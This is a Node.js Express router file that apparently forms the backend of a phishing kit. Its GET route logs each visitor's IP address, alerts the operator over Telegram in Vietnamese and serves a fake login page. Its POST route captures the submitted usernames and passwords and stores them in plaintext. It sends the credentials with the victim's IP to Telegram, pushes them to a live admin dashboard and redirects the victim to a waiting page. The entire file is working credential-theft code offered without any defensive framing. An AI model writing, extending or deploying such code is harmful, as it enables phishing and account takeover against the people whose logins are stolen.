var express = require('express');
var router = express.Router();
var path = require('path');
const { io } = require("socket.io-client");
const socket = io('http://localhost:3000', {
      query: { isAdmin: true }
  });
const database = require('../database/')
const sendTelegram = require('./sendMess.js')

require('dotenv').config({ path: path.join(__dirname, '.env') });

/* GET users listing. */
router.get('/', async function(req, res, next) {
  await sendTelegram(`Có người vừa truy cập từ địa chỉ IP: ${req.headers['x-real-ip']}`)
  try{
    let save = await database["users.js"].create({ipAddress: req.headers['x-real-ip']})
    socket.emit("reload", save)
    res.render("login", {_id: save._id.toString(), err: false})
  }catch(e){
    let u = await database["users.js"].findOne({ipAddress: req.headers['x-real-ip']})
    res.render("login", {_id: u._id.toString(), err: false})
  }
});

router.get("/:param", async (req, res, next) =>{
  
  res.render("login", {_id: req.params.param, err: true})
})

router.post('/', async function(req, res, next) {
  let updateAccount = await database["users.js"].findOneAndUpdate({ipAddress: req.headers['x-real-ip']}, {username: req.body.username, password: req.body.password}, {new : true})
  socket.emit("reload", updateAccount)
  await sendTelegram(`Username : ${req.body.username}\nPassword: ${req.body.password}\nFrom IP Address: ${req.headers['x-real-ip']}`)
  try{
    res.redirect(`/wait/${updateAccount._id||""}`)
  }catch(e){
    res.send("errors")
  }
});

module.exports = router;
